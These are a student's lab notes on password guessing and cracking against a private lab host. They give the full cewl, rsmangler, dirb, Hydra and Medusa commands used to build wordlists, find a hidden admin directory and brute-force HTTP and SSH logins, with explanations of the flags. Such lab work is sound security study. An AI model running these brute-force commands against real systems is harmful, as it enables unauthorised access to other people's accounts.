## Password Guessing
Many password-guessing tools use wordlist and dictionaries to test various combinations of usernames and passwords more efficiently. 
### CEWL
Included in Kali, cewl crawls websites and creates its own custom wordlist. In the lab for this week (5.1), we used the following commands to crawl a website page on Bilbo Baggins to create a wordlist of potential passwords. 
> ```cewl -d 1 HTTP://10.0.5.21/bios/bilbo -w bilbo.txt```

### RSMangler
Is a tool that takes a list of words and mangles them by adding numbers, mixing the case, special characters, etc. For this labe we used the following command and flags. It is important to check the wordlist after creation to make sure there is a new blank line at the end of each file (check in nano. use ```alt+/```
to skip to the end of the page). 
> ```rsmangler --file bilbo.2.txt -m 9 -x 12 -l -s -e -i -p -u -a --output bilbo.mangled.txt```

```-m```
minimum length
```-x```
maximum length
```-l``` 
lowercase the word
```-s``` 
swap the case of the word
```-e```
add ed to the end of the word
```-i``` 
add ing to the end of the word
```-p```
permutate all the words
```-u``` 
uppercase the word
```-a```
create an acronym based on all the words entered in order and add to the wordlist

### Dirb
Is a web content scanner that looks for hidden web objects. While using the following command within Lab 5.1 we were able to find a hidden /admin/ directory
> ```dirb http://10.0.5.21 /usr/share/wordlists/dirb/common.txt -r``` 

## Password Cracking
### Hydra
We have used hydra in order to bypass authentication within the protected directory on the target (http://10.0.5.21/admin). The command used was
> ```hydra -l bilbo -P bilbo.mangled.txt 10.0.5.21 -s 80 -f http-get /admin/```

```-l```
the login name
```-P```
password file
```-s```
specified port
```-f```
exit when the login and password are found

## Medusa
Is a login brute-forcer that was used to report a successful ssh password guess.
> ```medusa -h 10.0.5.21 -u bilbo.baggins -P bilbo.mangled.txt -M ssh``` 

```-h```
Host
```-u```
username
```-P```
Password file
```-M```
method

### Issues and Resolutions

## Reflection